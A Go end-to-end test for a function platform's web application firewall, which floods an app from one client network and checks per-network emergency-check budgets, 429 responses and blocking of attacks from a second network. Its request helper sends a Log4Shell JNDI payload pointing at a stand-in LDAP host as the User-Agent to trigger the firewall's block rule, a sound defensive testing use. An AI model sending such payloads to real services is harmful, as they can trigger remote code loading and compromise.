//go:build !no_pg

package e2e_test

import (
	"context"
	"io"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/onebox-faas/faas/pkg/api"
	"github.com/onebox-faas/faas/pkg/db"
	"github.com/onebox-faas/faas/pkg/db/pgtest"
	"github.com/onebox-faas/faas/pkg/e2etest"
)

// Two client networks for the per-network budget flood. Linux routes all of
// 127.0.0.0/8 to loopback, so a client bound to each is a different /24 to
// gatewayd-public with no forwarding headers or trusted ingress involved.
const (
	wafFloodNetworkAddr = "127.10.0.1"
	wafOtherNetworkAddr = "127.20.0.1"
)

// adr: 20261202210153 — amendments 4 and 5: while a block rule applies, one client
// network flooding an app past its share of the app's emergency checks (time or slots)
// gets 429 with Retry-After, and another network's requests to the same app
// are still checked: its attacks blocked, its benign requests served. With
// only observe rules the flooding network's skipped checks pass instead.
// FAAS_E2E_WAF_NETWORK_FLOOD=1 runs it (a load test: it drives one app as
// fast as FAAS_E2E_WAF_NETWORK_FLOOD_WORKERS clients can).
func TestEdgeWAFEmergencyNetworkBudget_E2E(t *testing.T) {
	if testing.Short() || os.Getenv("FAAS_E2E_WAF_NETWORK_FLOOD") != "1" {
		t.Skip("set FAAS_E2E_WAF_NETWORK_FLOOD=1 to flood gatewayd-internal's WAF emergency check from one network")
	}
	seconds := envInts(t, "FAAS_E2E_WAF_NETWORK_FLOOD_SECONDS", []int{10})[0]
	workers := envInts(t, "FAAS_E2E_WAF_NETWORK_FLOOD_WORKERS", []int{64})[0]
	rules := envInts(t, "FAAS_E2E_WAF_NETWORK_FLOOD_RULES", []int{50})[0]

	pool := pgtest.OpenMigrated(t)
	if pool == nil {
		return
	}
	ctx := context.Background()
	if err := db.MigrateUp(ctx, pool); err != nil {
		t.Fatalf("migrate: %v", err)
	}
	// gatewayd-public in front, as on every node: it forwards the client
	// address gatewayd-internal keys the network share on.
	h := e2etest.StartWithEnv(t, pool, e2etest.APID|e2etest.Gatewayd|e2etest.GatewaydPublic, []string{"FAAS_DOMAIN_DOCTOR_ENABLED=false"})
	releaseEdgeFeatures(t, pool)
	key := h.SeedAccount(ctx, api.PlanPro)
	host := seedWAFLoadApps(t, h, pool, key, 1, "none")[0]

	// GM-0001 (Log4Shell) blocks; the rest of the set observes and makes
	// each check cost what a full set costs.
	set := wafEmergencyLoadRules(t, rules)
	set.Rules[0].Mode = api.EdgeWAFEmergencyModeBlock
	writeWAFEmergencyLoadRules(t, pool, set)
	resetEdgeRuleCache(t, h)

	flood := wafNetworkClient(t, wafFloodNetworkAddr, workers)
	other := wafNetworkClient(t, wafOtherNetworkAddr, 4)
	base := h.EdgeURL()

	// Warm the rule set and both networks' connections.
	for _, c := range []*http.Client{flood, other} {
		if got := wafNetworkSend(t, c, base, host, false); got.status != http.StatusOK {
			t.Fatalf("warm-up: status %d", got.status)
		}
	}

	run := func(t *testing.T) (floodRes, otherRes wafNetworkTally, delta wafInlineScrape) {
		before, skipsBefore := scrapeWAFInline(t, h), scrapeWAFEmergencySkips(t, h)
		floodRes, otherRes = wafNetworkPhase(t, flood, other, base, host, workers, time.Duration(seconds)*time.Second)
		delta = scrapeWAFInline(t, h).minus(before)
		skips := scrapeWAFEmergencySkips(t, h)
		for reason, n := range skipsBefore {
			skips[reason] -= n
		}
		t.Logf("flood network %s: %d requests (%.0f/s) %v, 429 without Retry-After %d; other network %s: benign %v, attacks %v; checks %v; skips by reason %v",
			wafFloodNetworkAddr, floodRes.total(), float64(floodRes.total())/float64(seconds), floodRes.statuses, floodRes.noRetryAfter,
			wafOtherNetworkAddr, otherRes.benign, otherRes.attacks, delta.emergencyOutcomes, skips)
		return floodRes, otherRes, delta
	}

	t.Run("block", func(t *testing.T) {
		floodRes, otherRes, delta := run(t)
		if floodRes.statuses[http.StatusTooManyRequests] == 0 || delta.emergencyOutcomes["refused"] == 0 {
			t.Fatalf("the flooding network was never refused (%v, checks %v): raise FAAS_E2E_WAF_NETWORK_FLOOD_WORKERS until it exceeds its %d ms/s share",
				floodRes.statuses, delta.emergencyOutcomes, api.EdgeWAFEmergencyMsPerNetworkPerSecond)
		}
		if floodRes.noRetryAfter > 0 {
			t.Errorf("%d of the flooding network's 429s carried no Retry-After", floodRes.noRetryAfter)
		}
		// A 503 is the harness's local Postgres timing out a policy read
		// under the flood (policy_unavailable), not a WAF answer; only WAF
		// answers are judged.
		if n := floodRes.statuses[http.StatusForbidden]; n > 0 {
			t.Errorf("the flooding network's benign requests were blocked %d times: %v", n, floodRes.statuses)
		}
		if n := otherRes.benign[http.StatusForbidden] + otherRes.benign[http.StatusTooManyRequests]; n > 0 || otherRes.benign[http.StatusOK] == 0 {
			t.Errorf("the other network's benign requests were refused or never served: %v", otherRes.benign)
		}
		if otherRes.attacks[http.StatusOK] > 0 || otherRes.attacks[http.StatusForbidden] == 0 {
			t.Errorf("the other network's attacks were not all blocked: %v", otherRes.attacks)
		}
		// Amendment 5: the flood holds at most its slot share, so its own
		// requests are refused rather than skipped unchecked after a slot
		// wait. Load on the box can still skip a within-share check as busy.
		t.Logf("checks skipped unchecked while the block rule applied: %v", delta.emergencyOutcomes["skipped"])
	})

	t.Run("observe", func(t *testing.T) {
		set.Rules[0].Mode = api.EdgeWAFEmergencyModeObserve
		writeWAFEmergencyLoadRules(t, pool, set)
		resetEdgeRuleCache(t, h)
		floodRes, otherRes, delta := run(t)
		if n := floodRes.statuses[http.StatusTooManyRequests]; n > 0 || delta.emergencyOutcomes["refused"] > 0 {
			t.Errorf("observe-only rules refused the flooding network %d times (checks %v)", n, delta.emergencyOutcomes)
		}
		if delta.emergencyOutcomes["skipped"] == 0 {
			t.Errorf("the flooding network never went over its share (checks %v): the observe phase proves nothing", delta.emergencyOutcomes)
		}
		if otherRes.attacks[http.StatusForbidden]+otherRes.attacks[http.StatusTooManyRequests] > 0 || otherRes.attacks[http.StatusOK] == 0 {
			t.Errorf("an observe rule changed the other network's attack answers: %v", otherRes.attacks)
		}
		if delta.emergencyMatches == 0 {
			t.Errorf("observe recorded no match for the other network's attacks")
		}
	})
}

// scrapeWAFEmergencySkips sums gatewayd-internal's emergency check skips by
// reason (gateway_waf_emergency_skips_total, all apps).
func scrapeWAFEmergencySkips(t *testing.T, h *e2etest.Harness) map[string]float64 {
	t.Helper()
	const name = "gateway_waf_emergency_skips_total{"
	resp, err := h.HTTPClient().Get(h.GatewayControlURL + "/metrics")
	if err != nil {
		t.Fatalf("scrape gatewayd-internal metrics: %v", err)
	}
	defer func() { _ = resp.Body.Close() }()
	raw, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	out := map[string]float64{}
	for line := range strings.Lines(string(raw)) {
		end := strings.LastIndexByte(line, '}')
		if !strings.HasPrefix(line, name) || end < 0 {
			continue
		}
		if n, err := strconv.ParseFloat(strings.TrimSpace(line[end+1:]), 64); err == nil {
			out[labelValue(line[len(name):end], "reason")] += n
		}
	}
	return out
}

// wafNetworkClient sends every request from local address addr.
func wafNetworkClient(t *testing.T, addr string, conns int) *http.Client {
	t.Helper()
	ip := net.ParseIP(addr)
	if ip == nil {
		t.Fatalf("bad local address %q", addr)
	}
	dialer := &net.Dialer{LocalAddr: &net.TCPAddr{IP: ip}, Timeout: 5 * time.Second}
	return &http.Client{Timeout: 10 * time.Second, Transport: &http.Transport{
		DialContext: dialer.DialContext, MaxIdleConns: conns, MaxIdleConnsPerHost: conns, IdleConnTimeout: 30 * time.Second,
	}}
}

type wafNetworkAnswer struct {
	status     int
	retryAfter string
}

// wafNetworkSend sends one benign request, or with attack a Log4Shell one
// GM-0001 matches.
func wafNetworkSend(t *testing.T, c *http.Client, base, host string, attack bool) wafNetworkAnswer {
	req, err := http.NewRequestWithContext(t.Context(), http.MethodGet, base+"/?q=hello", nil)
	if err != nil {
		t.Fatal(err)
	}
	req.Host = host
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36")
	if attack {
		req.Header.Set("User-Agent", "${jndi:ldap://203.0.113.9:1389/a}")
	}
	resp, err := c.Do(req)
	if err != nil {
		return wafNetworkAnswer{status: -1}
	}
	_ = resp.Body.Close()
	return wafNetworkAnswer{status: resp.StatusCode, retryAfter: resp.Header.Get("Retry-After")}
}

// wafNetworkTally is what one network saw in a phase.
type wafNetworkTally struct {
	statuses        map[int]int // the flooding network's answers
	noRetryAfter    int
	benign, attacks map[int]int // the other network's answers by kind
}

func (r wafNetworkTally) total() int {
	n := 0
	for _, c := range r.statuses {
		n += c
	}
	return n
}

// wafNetworkPhase floods from one network with workers closed-loop clients
// and, at the same time, sends the other network 20 requests a second, every
// other one an attack.
func wafNetworkPhase(t *testing.T, flood, other *http.Client, base, host string, workers int, d time.Duration) (floodRes, otherRes wafNetworkTally) {
	floodRes = wafNetworkTally{statuses: map[int]int{}}
	otherRes = wafNetworkTally{benign: map[int]int{}, attacks: map[int]int{}}
	var mu sync.Mutex
	var wg sync.WaitGroup
	stop := time.Now().Add(d)
	for range workers {
		wg.Go(func() {
			for time.Now().Before(stop) {
				got := wafNetworkSend(t, flood, base, host, false)
				mu.Lock()
				floodRes.statuses[got.status]++
				if got.status == http.StatusTooManyRequests && got.retryAfter == "" {
					floodRes.noRetryAfter++
				}
				mu.Unlock()
			}
		})
	}
	wg.Go(func() {
		tick := time.NewTicker(50 * time.Millisecond)
		defer tick.Stop()
		for i := 0; time.Now().Before(stop); i++ {
			<-tick.C
			attack := i%2 == 1
			got := wafNetworkSend(t, other, base, host, attack)
			mu.Lock()
			if attack {
				otherRes.attacks[got.status]++
			} else {
				otherRes.benign[got.status]++
			}
			mu.Unlock()
		}
	})
	wg.Wait()
	return floodRes, otherRes
}
